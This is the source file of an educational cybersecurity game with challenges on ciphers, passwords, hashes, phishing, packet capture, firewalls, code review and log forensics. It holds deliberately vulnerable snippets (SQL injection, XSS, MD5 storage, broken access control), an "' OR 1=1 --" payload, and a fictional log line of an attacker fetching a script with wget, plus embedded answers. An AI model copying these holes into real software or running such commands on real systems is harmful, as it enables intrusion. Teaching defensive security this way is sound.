"use client";

import { useEffect, useMemo, useState } from "react";
import LabShell, { Done } from "../LabShell";
import { useGame } from "../GameProvider";
import { sha256 } from "../lib/sha256";
import { sfx } from "../lib/sfx";
import { FW_HOSTS, FW_PORTS, FW_TESTS, type Rule, analyzePassword, caesar, firewall } from "./logic";

const norm = (s: string) => s.toUpperCase().replace(/[^A-Z0-9]/g, "");

/* ---------------------------------------------------------------- caesar */
function Caesar() {
  const { complete, isDone } = useGame();
  const CIPHER = "OHVV WKHRUB. PRUH EXLOGLQJ.";
  const [shift, setShift] = useState(0);
  const [ans, setAns] = useState("");
  const [msg, setMsg] = useState("");
  const submit = () => {
    if (norm(ans) === norm(caesar(CIPHER, -3))) { complete("h-caesar"); setMsg(""); }
    else { sfx.error(); setMsg("Not quite — that's not the plaintext. Keep turning the wheel."); }
  };
  return (
    <div className="panel">
      <div className="win-bar"><i /><i /><i /><span>cipher-wheel</span></div>
      <div className="pad stack">
        <p className="muted mono">INTERCEPTED:</p>
        <p className="big-out" style={{ color: "var(--red)" }}>{CIPHER}</p>
        <label className="lbl">Shift back by {shift}
          <input type="range" min={0} max={25} value={shift} onChange={(e) => { setShift(+e.target.value); sfx.blip(); }} />
        </label>
        <p className="muted mono">DECODED WITH SHIFT −{shift}:</p>
        <p className="big-out">{caesar(CIPHER, -shift)}</p>
        <div className="row">
          <input className="input" style={{ flex: 1 }} placeholder="Type the decrypted message" value={ans} onChange={(e) => setAns(e.target.value)} onKeyDown={(e) => e.key === "Enter" && submit()} aria-label="Decrypted message" />
          <button className="btn" onClick={submit}>Submit</button>
        </div>
        {msg && <p className="bad">{msg}</p>}
        <Done show={isDone("h-caesar")}>Decrypted. Fun fact: Julius Caesar really used shift 3.</Done>
      </div>
    </div>
  );
}

/* -------------------------------------------------------------- password */
function Password() {
  const { complete, isDone } = useGame();
  const [pw, setPw] = useState("");
  const [show, setShow] = useState(false);
  const r = analyzePassword(pw);
  const colors = ["#ff3b6b", "#f97316", "#facc15", "#22d3ee", "#4ade80"];
  const labels = ["VERY WEAK", "WEAK", "FAIR", "GOOD", "STRONG"];
  useEffect(() => { if (r.score === 4) complete("h-password"); }, [r.score, complete]);
  return (
    <div className="panel">
      <div className="win-bar"><i /><i /><i /><span>password-analyzer · runs locally, nothing is sent</span></div>
      <div className="pad stack">
        <div className="row">
          <input className="input" style={{ flex: 1 }} type={show ? "text" : "password"} value={pw} onChange={(e) => setPw(e.target.value)} placeholder="Try a password (never a real one!)" aria-label="Password to analyze" />
          <button className="btn ghost sm" onClick={() => setShow(!show)}>{show ? "hide" : "show"}</button>
        </div>
        <div className="meter"><i style={{ width: `${pw ? (r.score + 1) * 20 : 0}%`, background: colors[r.score] }} /></div>
        <dl className="kv">
          <dt>strength</dt><dd style={{ color: colors[r.score] }}>{pw ? `${labels[r.score]} (${r.score}/4)` : "—"}</dd>
          <dt>entropy</dt><dd>{r.entropy} bits</dd>
          <dt>offline crack time</dt><dd>{pw ? r.crack : "—"} <span className="muted">@ 10 billion guesses/s</span></dd>
        </dl>
        <div className="checks">{r.checks.map((c) => <span key={c.label} className={c.ok ? "on" : ""}>{c.ok ? "✔" : "·"} {c.label}</span>)}</div>
        {r.warning && <p className="warn">⚠ {r.warning}</p>}
        <Done show={isDone("h-password")}>Strong! Length is king — use a password manager for real accounts.</Done>
      </div>
    </div>
  );
}

/* ------------------------------------------------------------------ hash */
function Hashes() {
  const { complete, isDone } = useGame();
  const [text, setText] = useState("hello");
  const leaked = useMemo(() => [
    { h: sha256("LESS THEORY. MORE BUILDING."), a: "SHA-256" },
    { h: "5f4dcc3b5aa765d61d8327deb882cf99", a: "MD5" },
    { h: "aaf4c61ddcc5e8a2dabede0f3b482cd9aea9434d", a: "SHA-1" },
  ], []);
  const [picks, setPicks] = useState<string[]>(["", "", ""]);
  const [checked, setChecked] = useState(false);
  const allRight = leaked.every((l, i) => picks[i] === l.a);
  const check = () => { setChecked(true); if (allRight) complete("h-hash"); else sfx.error(); };
  return (
    <>
      <div className="panel">
        <div className="win-bar"><i /><i /><i /><span>sha256-generator</span></div>
        <div className="pad stack">
          <input className="input" value={text} onChange={(e) => setText(e.target.value)} aria-label="Text to hash" />
          <p className="hash">{sha256(text)}</p>
          <p className="muted" style={{ fontSize: 13 }}>Change one character and the whole hash changes. Hashes are one-way: you can’t “decrypt” them — attackers guess inputs instead.</p>
        </div>
      </div>
      <div className="panel">
        <div className="win-bar"><i /><i /><i /><span>leaked_hashes.txt</span></div>
        <div className="pad stack">
          {leaked.map((l, i) => (
            <div key={i} className="grid2" style={{ alignItems: "center" }}>
              <code className="hash" style={{ color: checked ? (picks[i] === l.a ? "var(--green)" : "var(--red)") : undefined }}>{l.h}</code>
              <select className="select" value={picks[i]} onChange={(e) => { const p = [...picks]; p[i] = e.target.value; setPicks(p); setChecked(false); }} aria-label={`Algorithm for hash ${i + 1}`}>
                <option value="">— identify —</option><option>MD5</option><option>SHA-1</option><option>SHA-256</option>
              </select>
            </div>
          ))}
          <div className="row"><button className="btn" onClick={check}>Check</button>{checked && !allRight && <span className="bad">Some are wrong. Count the characters: {leaked.map((l) => l.h.length).join(", ")}.</span>}</div>
          <Done show={isDone("h-hash")}>Identified. MD5 and SHA-1 are broken for security — use bcrypt/argon2 for passwords.</Done>
        </div>
      </div>
    </>
  );
}

/* ----------------------------------------------------------------- phish */
const MAILS = [
  { from: "it-support@niu-universlty.example", subj: "URGENT: account suspended in 24h", body: "We detected unusual activity. Verify your password within 24 hours at http://niu-login.verify-account.example or lose access.", phish: true, why: "Look-alike domain (universlty), urgency and a password request." },
  { from: "events@niu-university.example", subj: "Club campaign schedule", body: "Campaigning runs until Saturday. Candidates may put up posters in the main block only.", phish: false, why: "Expected sender, no links, no requests." },
  { from: "promo@rewards-amaz0n-in.shop", subj: "You won a MacBook!! Pay ₹99 shipping", body: "Claim your prize now — enter card details to pay the small shipping fee.", phish: true, why: "Too good to be true + payment details + fake brand domain." },
  { from: "principal.office.niu@gmail.com", subj: "Need a quick favour", body: "I'm in a meeting. Buy 5 Google Play gift cards and send me the codes. Will repay.", phish: true, why: "Gift-card scam, free webmail impersonating an official." },
  { from: "noreply@github.com", subj: "[GitHub] A new SSH key was added", body: "A new public key was added to your account. If this wasn't you, review your keys at github.com/settings/keys.", phish: false, why: "Real domain, informational, points you to the real site — still, check it yourself." },
];
function Phish() {
  const { complete, isDone } = useGame();
  const [marks, setMarks] = useState<(boolean | null)[]>(MAILS.map(() => null));
  const [checked, setChecked] = useState(false);
  const right = MAILS.filter((m, i) => marks[i] === m.phish).length;
  const check = () => { setChecked(true); if (right === MAILS.length) complete("h-phish"); else sfx.error(); };
  return (
    <div className="stack">
      {MAILS.map((m, i) => (
        <div key={i} className={`mail ${checked && marks[i] !== null ? (marks[i] === m.phish ? "right" : "wrong") : ""}`}>
          <div className="mail-h"><span>From: <b>{m.from}</b></span><span>{m.subj}</span></div>
          <p>{m.body}</p>
          <div className="row">
            <div className="seg" role="group" aria-label={`Classify email ${i + 1}`}>
              <button className={marks[i] === true ? "on" : ""} onClick={() => { const n = [...marks]; n[i] = true; setMarks(n); setChecked(false); }}>PHISHING</button>
              <button className={marks[i] === false ? "on" : ""} onClick={() => { const n = [...marks]; n[i] = false; setMarks(n); setChecked(false); }}>LEGIT</button>
            </div>
            {checked && marks[i] !== null && <span className="why">{marks[i] === m.phish ? "✔ " : "✖ "}{m.why}</span>}
          </div>
        </div>
      ))}
      <div className="row"><button className="btn" onClick={check} disabled={marks.includes(null)}>Submit ({marks.filter((x) => x !== null).length}/{MAILS.length} marked)</button>{checked && right < MAILS.length && <span className="bad">{right}/{MAILS.length} correct</span>}</div>
      <Done show={isDone("h-phish")}>Inbox defended. Most real breaches start with an email like these.</Done>
    </div>
  );
}

/* --------------------------------------------------------------- packets */
const PKTS = [
  { t: "0.000", src: "10.13.37.5", dst: "10.13.37.1", p: "DNS", info: "Standard query A portal.niu-lab.example", pay: "query: portal.niu-lab.example A" },
  { t: "0.004", src: "10.13.37.1", dst: "10.13.37.5", p: "DNS", info: "Standard query response A 10.13.37.10", pay: "answer: portal.niu-lab.example A 10.13.37.10" },
  { t: "0.010", src: "10.13.37.5", dst: "10.13.37.10", p: "TCP", info: "51514 → 443 [SYN]", pay: "(handshake)" },
  { t: "0.021", src: "10.13.37.5", dst: "10.13.37.10", p: "TLS", info: "Client Hello", pay: "(encrypted — contents unreadable, as they should be)" },
  { t: "0.140", src: "10.13.37.10", dst: "10.13.37.5", p: "TLS", info: "Application Data", pay: "17 03 03 00 9a 4f e1 … (encrypted)" },
  { t: "1.802", src: "10.13.37.8", dst: "10.13.37.10", p: "HTTP", info: "GET /notice-board HTTP/1.1", pay: "GET /notice-board HTTP/1.1\nHost: 10.13.37.10\nUser-Agent: Mozilla/5.0" },
  { t: "2.330", src: "10.13.37.8", dst: "10.13.37.10", p: "HTTP", info: "POST /login HTTP/1.1 (application/x-www-form-urlencoded)", pay: "POST /login HTTP/1.1\nHost: 10.13.37.10\nContent-Type: application/x-www-form-urlencoded\n\nusername=riya.k&password=sunflower22" },
  { t: "2.331", src: "10.13.37.10", dst: "10.13.37.8", p: "HTTP", info: "HTTP/1.1 302 Found", pay: "HTTP/1.1 302 Found\nLocation: /dashboard\nSet-Cookie: sid=8f2c…" },
  { t: "3.004", src: "10.13.37.5", dst: "10.13.37.1", p: "DNS", info: "Standard query TXT club.niu-lab.example", pay: "query: club.niu-lab.example TXT" },
  { t: "3.007", src: "10.13.37.1", dst: "10.13.37.5", p: "DNS", info: "Standard query response TXT", pay: 'answer: club.niu-lab.example TXT "v=spf1 -all" "note=TklVe2Ruc190eDdfbDM0a30="' },
  { t: "4.210", src: "10.13.37.77", dst: "10.13.37.5", p: "RTSP", info: "RTSP/1.0 200 OK (camera stream)", pay: "RTSP/1.0 200 OK\nCSeq: 2\nContent-Base: rtsp://10.13.37.77/stream1" },
  { t: "4.900", src: "10.13.37.8", dst: "10.13.37.77", p: "TELNET", info: "Telnet data", pay: "login: admin\n(the camera still accepts plaintext telnet — fix it in Firewall Architect)" },
];
function Packets() {
  const { complete, isDone } = useGame();
  const [filter, setFilter] = useState("");
  const [sel, setSel] = useState<number | null>(null);
  const [ans, setAns] = useState("");
  const [msg, setMsg] = useState("");
  const rows = PKTS.map((p, i) => ({ ...p, i })).filter((p) => !filter || `${p.p} ${p.src} ${p.dst} ${p.info}`.toLowerCase().includes(filter.toLowerCase()));
  const submit = () => { if (ans.trim() === "sunflower22") { complete("h-packets"); setMsg(""); } else { sfx.error(); setMsg("That's not the leaked password."); } };
  return (
    <div className="panel">
      <div className="win-bar"><i /><i /><i /><span>capture.pcap — sample data, fictional network</span></div>
      <div className="pad row">
        <input className="input" style={{ flex: 1 }} placeholder="filter: http, dns, tls, 10.13.37.10 …" value={filter} onChange={(e) => setFilter(e.target.value)} aria-label="Packet filter" />
        {["http", "dns", "tls", ""].map((f) => <button key={f || "all"} className="btn ghost sm" onClick={() => setFilter(f)}>{f || "all"}</button>)}
      </div>
      <div className="scroll scroll-y">
        <table className="tbl">
          <thead><tr><th>No.</th><th>Time</th><th>Source</th><th>Destination</th><th>Proto</th><th>Info</th></tr></thead>
          <tbody>
            {rows.map((p) => (
              <tr key={p.i} className={`click ${sel === p.i ? "sel" : ""}`} onClick={() => { setSel(p.i); sfx.blip(); }} tabIndex={0} onKeyDown={(e) => e.key === "Enter" && setSel(p.i)}>
                <td>{p.i + 1}</td><td>{p.t}</td><td>{p.src}</td><td>{p.dst}</td><td style={{ color: p.p === "HTTP" ? "var(--yellow)" : p.p === "TELNET" ? "var(--red)" : undefined }}>{p.p}</td><td>{p.info}</td>
              </tr>
            ))}
            {!rows.length && <tr><td colSpan={6} className="muted">No packets match that filter.</td></tr>}
          </tbody>
        </table>
      </div>
      <div className="payload">{sel === null ? "Click a packet to inspect its payload." : PKTS[sel].pay}</div>
      <div className="pad stack">
        <div className="row">
          <input className="input" style={{ flex: 1 }} placeholder="Leaked password" value={ans} onChange={(e) => setAns(e.target.value)} onKeyDown={(e) => e.key === "Enter" && submit()} aria-label="Leaked password" />
          <button className="btn" onClick={submit}>Submit</button>
        </div>
        {msg && <p className="bad">{msg}</p>}
        <Done show={isDone("h-packets")}>Found it. That’s why every login page must use HTTPS. (Psst — one DNS packet hides a CTF flag.)</Done>
      </div>
    </div>
  );
}

/* -------------------------------------------------------------- firewall */
function Firewall() {
  const { complete, isDone } = useGame();
  const [rules, setRules] = useState<Rule[]>([{ action: "ALLOW", src: "any", dst: "web", port: "443" }]);
  const [policy, setPolicy] = useState<"ALLOW" | "DENY">("ALLOW");
  const [ran, setRan] = useState(false);
  const results = FW_TESTS.map((t) => ({ t, r: firewall(rules, policy, t) }));
  const pass = results.every((x) => x.r.verdict === x.t.expect);
  const upd = (i: number, k: keyof Rule, v: string) => { setRules(rules.map((r, j) => (j === i ? { ...r, [k]: v } : r))); setRan(false); };
  const move = (i: number, d: number) => { const n = [...rules]; const [x] = n.splice(i, 1); n.splice(i + d, 0, x); setRules(n); setRan(false); };
  const runTests = () => { setRan(true); if (pass) complete("h-firewall"); else sfx.error(); };
  const lineCol = (dst: string) => { const res = results.filter((x) => x.t.dst === dst && x.t.src === "internet"); return res.some((x) => x.r.verdict === "ALLOW") ? "var(--green)" : "var(--red)"; };
  return (
    <>
      <div className="panel">
        <div className="win-bar"><i /><i /><i /><span>topology — simulated lab network</span></div>
        <svg className="topo" viewBox="0 0 640 220" role="img" aria-label="Internet and LAN connect through the firewall to the web server, database and CCTV camera">
          <path className="wire" d="M90 60 H250" /><path className="wire" d="M90 160 H250" />
          {(["web", "db", "cctv"] as const).map((h, i) => <path key={h} d={`M330 110 L480 ${40 + i * 70}`} fill="none" stroke={ran ? lineCol(h) : "rgba(34,211,238,.25)"} strokeWidth={2} strokeDasharray={ran ? "0" : "4 4"} />)}
          <rect x="20" y="40" width="70" height="40" rx="8" fill="#10141f" stroke="#ff3b6b" /><text x="55" y="64" textAnchor="middle">Internet</text>
          <rect x="20" y="140" width="70" height="40" rx="8" fill="#10141f" stroke="#4ade80" /><text x="55" y="164" textAnchor="middle">LAN</text>
          <rect x="250" y="80" width="80" height="60" rx="10" fill="#1a1030" stroke="#a855f7" /><text x="290" y="106" textAnchor="middle">FIREWALL</text><text x="290" y="124" textAnchor="middle" fill="#7b8aa3">{rules.length} rules</text>
          {(["web", "db", "cctv"] as const).map((h, i) => (
            <g key={h}><rect x="480" y={20 + i * 70} width="140" height="40" rx="8" fill="#10141f" stroke="#22d3ee" /><text x="550" y={38 + i * 70} textAnchor="middle">{FW_HOSTS[h].label}</text><text x="550" y={52 + i * 70} textAnchor="middle" fill="#7b8aa3">{FW_HOSTS[h].ip} :{FW_HOSTS[h].ports.join(",")}</text></g>
          ))}
        </svg>
      </div>
      <div className="panel">
        <div className="win-bar"><i /><i /><i /><span>rules.conf — first match wins</span></div>
        <div className="pad fw-rules">
          {rules.map((r, i) => (
            <div key={i} className="fw-rule">
              <span className="n">{i + 1}</span>
              <select className="select" value={r.action} onChange={(e) => upd(i, "action", e.target.value)} aria-label="Action"><option>ALLOW</option><option>DENY</option></select>
              <select className="select" value={r.src} onChange={(e) => upd(i, "src", e.target.value)} aria-label="From"><option value="any">from any</option><option value="internet">from internet</option><option value="lan">from LAN</option></select>
              <select className="select" value={r.dst} onChange={(e) => upd(i, "dst", e.target.value)} aria-label="To"><option value="any">to any</option><option value="web">to web</option><option value="db">to db</option><option value="cctv">to cctv</option></select>
              <select className="select" value={r.port} onChange={(e) => upd(i, "port", e.target.value)} aria-label="Port">{FW_PORTS.map((p) => <option key={p} value={p}>port {p}</option>)}</select>
              <span className="row" style={{ gap: 4, flexWrap: "nowrap" }}>
                <button className="icon-btn" disabled={i === 0} onClick={() => move(i, -1)} aria-label="Move rule up">↑</button>
                <button className="icon-btn" disabled={i === rules.length - 1} onClick={() => move(i, 1)} aria-label="Move rule down">↓</button>
                <button className="icon-btn" onClick={() => { setRules(rules.filter((_, j) => j !== i)); setRan(false); }} aria-label="Delete rule">✕</button>
              </span>
            </div>
          ))}
          <div className="row">
            <button className="btn ghost sm" onClick={() => { setRules([...rules, { action: "ALLOW", src: "lan", dst: "any", port: "any" }]); setRan(false); }} disabled={rules.length >= 8}>+ Add rule</button>
            <label className="row mono" style={{ fontSize: 13 }}>default policy
              <select className="select" style={{ width: 110 }} value={policy} onChange={(e) => { setPolicy(e.target.value as "ALLOW" | "DENY"); setRan(false); }} aria-label="Default policy"><option>ALLOW</option><option>DENY</option></select>
            </label>
            <button className="btn" onClick={runTests}>▶ Run security tests</button>
          </div>
        </div>
      </div>
      {ran && (
        <div className="panel pad tests">
          {results.map(({ t, r }, i) => {
            const ok = r.verdict === t.expect;
            return (
              <div key={i} className={`test ${ok ? "pass" : "fail"}`} style={{ animationDelay: `${i * 80}ms` }}>
                <span>{ok ? "✔" : "✖"}</span>
                <span>{t.src} → {t.dst}:{t.port} should be {t.expect}</span>
                <span>got {r.verdict} {r.rule >= 0 ? `(rule ${r.rule + 1})` : "(default)"}</span>
                <small>{t.why}</small>
              </div>
            );
          })}
        </div>
      )}
      <Done show={isDone("h-firewall")}>Locked down: least privilege — deny by default, allow only what’s needed.</Done>
    </>
  );
}

/* --------------------------------------------------------------- webvuln */
const SNIPPETS = [
  { code: `app.post("/login", (req, res) => {\n  db.query("SELECT * FROM users WHERE email = '" + req.body.email + "'");\n});`, a: "SQL Injection", why: "User input is glued into SQL. ' OR 1=1 -- logs in as anyone. Use parameterised queries." },
  { code: `const text = new URLSearchParams(location.search).get("comment");\ndocument.querySelector("#c").innerHTML = text;`, a: "XSS", why: "URL input is rendered as HTML, so a <script> in the link runs. Use textContent." },
  { code: `const hash = md5(req.body.password);\nawait db.users.insert({ email, hash });`, a: "Insecure password storage", why: "MD5 is fast and unsalted — billions of guesses/sec. Use bcrypt or argon2." },
  { code: `app.get("/admin", (req, res) => {\n  if (req.query.isAdmin === "true") return res.send(adminPanel());\n});`, a: "Broken access control", why: "Anyone can add ?isAdmin=true. Check the server-side session/role." },
  { code: `db.query("SELECT * FROM users WHERE id = ?", [req.params.id]);`, a: "None", why: "Parameterised query — input can't change the SQL. Safe." },
];
const VULNS = ["SQL Injection", "XSS", "Insecure password storage", "Broken access control", "None"];
function WebVuln() {
  const { complete, isDone } = useGame();
  const [picks, setPicks] = useState<string[]>(SNIPPETS.map(() => ""));
  const [checked, setChecked] = useState(false);
  const right = SNIPPETS.filter((s, i) => picks[i] === s.a).length;
  const check = () => { setChecked(true); if (right === SNIPPETS.length) complete("h-webvuln"); else sfx.error(); };
  return (
    <div className="stack">
      {SNIPPETS.map((s, i) => (
        <div key={i} className="panel">
          <div className="win-bar"><i /><i /><i /><span>snippet_{i + 1}.js</span></div>
          <pre className="code-peek" style={{ borderRadius: 0 }}>{s.code}</pre>
          <div className="pad row">
            <select className="select" style={{ maxWidth: 320 }} value={picks[i]} onChange={(e) => { const p = [...picks]; p[i] = e.target.value; setPicks(p); setChecked(false); }} aria-label={`Vulnerability in snippet ${i + 1}`}>
              <option value="">— what's wrong? —</option>{VULNS.map((v) => <option key={v}>{v}</option>)}
            </select>
            {checked && <span className={picks[i] === s.a ? "ok" : "bad"} style={{ fontSize: 13 }}>{picks[i] === s.a ? `✔ ${s.why}` : "✖ look again"}</span>}
          </div>
        </div>
      ))}
      <div className="row"><button className="btn" onClick={check} disabled={picks.includes("")}>Submit review</button>{checked && right < SNIPPETS.length && <span className="bad">{right}/{SNIPPETS.length} correct</span>}</div>
      <Done show={isDone("h-webvuln")}>Code review passed. These four bugs cause a huge share of real breaches (OWASP Top 10).</Done>
    </div>
  );
}

/* ------------------------------------------------------------- forensics */
const LOG = `Nov 27 02:11:07 lab-srv sshd[811]: Accepted publickey for deploy from 10.13.37.5 port 40122 ssh2
Nov 27 02:13:40 lab-srv sshd[902]: Failed password for root from 198.51.100.23 port 39001 ssh2
Nov 27 02:13:44 lab-srv sshd[902]: Failed password for root from 198.51.100.23 port 39001 ssh2
Nov 27 02:14:01 lab-srv sshd[915]: Failed password for admin from 203.0.113.66 port 51101 ssh2
Nov 27 02:14:04 lab-srv sshd[915]: Failed password for admin from 203.0.113.66 port 51103 ssh2
Nov 27 02:14:08 lab-srv sshd[915]: Failed password for admin from 203.0.113.66 port 51104 ssh2
Nov 27 02:14:12 lab-srv sshd[916]: Failed password for admin from 203.0.113.66 port 51108 ssh2
Nov 27 02:14:19 lab-srv sshd[916]: Failed password for admin from 203.0.113.66 port 51110 ssh2
Nov 27 02:14:25 lab-srv sshd[917]: Failed password for admin from 203.0.113.66 port 51113 ssh2
Nov 27 02:14:31 lab-srv sshd[917]: Failed password for admin from 203.0.113.66 port 51115 ssh2
Nov 27 02:14:40 lab-srv sshd[918]: Failed password for admin from 203.0.113.66 port 51118 ssh2
Nov 27 02:14:53 lab-srv sshd[919]: Accepted password for admin from 203.0.113.66 port 51122 ssh2
Nov 27 02:15:02 lab-srv sudo:    admin : TTY=pts/1 ; PWD=/home/admin ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.66/x.sh
Nov 27 02:19:30 lab-srv sshd[930]: Accepted publickey for deploy from 10.13.37.5 port 40188 ssh2`;
function Forensics() {
  const { complete, isDone } = useGame();
  const [q, setQ] = useState("");
  const [ip, setIp] = useState("");
  const [time, setTime] = useState("");
  const [msg, setMsg] = useState("");
  const lines = LOG.split("\n").filter((l) => !q || l.toLowerCase().includes(q.toLowerCase()));
  const submit = () => {
    const okIp = ip.trim() === "203.0.113.66", okT = time.trim() === "02:14:53";
    if (okIp && okT) { complete("h-forensics"); setMsg(""); }
    else { sfx.error(); setMsg(`${okIp ? "IP ✔" : "IP ✖"} · ${okT ? "time ✔" : "time ✖ (HH:MM:SS of the successful login)"}`); }
  };
  return (
    <div className="panel">
      <div className="win-bar"><i /><i /><i /><span>/var/log/auth.log — fictional server, documentation IP ranges</span></div>
      <div className="pad"><input className="input" placeholder="grep… (try: Failed, Accepted, 203.0.113.66)" value={q} onChange={(e) => setQ(e.target.value)} aria-label="Filter log lines" /></div>
      <div className="payload scroll-y" style={{ maxHeight: 300 }}>
        {lines.map((l, i) => <div key={i} style={{ color: l.includes("Accepted password") ? "var(--yellow)" : l.includes("Failed") ? "#ff9ab0" : undefined }}>{l}</div>)}
        {!lines.length && <div className="muted">no matches</div>}
      </div>
      <div className="pad stack">
        <div className="grid2">
          <label className="lbl">Attacker IP<input className="input" value={ip} onChange={(e) => setIp(e.target.value)} placeholder="x.x.x.x" /></label>
          <label className="lbl">Time of breach<input className="input" value={time} onChange={(e) => setTime(e.target.value)} placeholder="HH:MM:SS" onKeyDown={(e) => e.key === "Enter" && submit()} /></label>
        </div>
        <div className="row"><button className="btn" onClick={submit}>Submit findings</button>{msg && <span className="bad">{msg}</span>}</div>
        <Done show={isDone("h-forensics")}>Case closed: brute force → login → malware download. Fix: keys-only SSH + fail2ban + no password logins.</Done>
      </div>
    </div>
  );
}

export default function HackingLab() {
  return (
    <LabShell lab="hacking" render={(id) => {
      switch (id) {
        case "h-caesar": return <Caesar />;
        case "h-password": return <Password />;
        case "h-hash": return <Hashes />;
        case "h-phish": return <Phish />;
        case "h-packets": return <Packets />;
        case "h-firewall": return <Firewall />;
        case "h-webvuln": return <WebVuln />;
        default: return <Forensics />;
      }
    }} />
  );
}
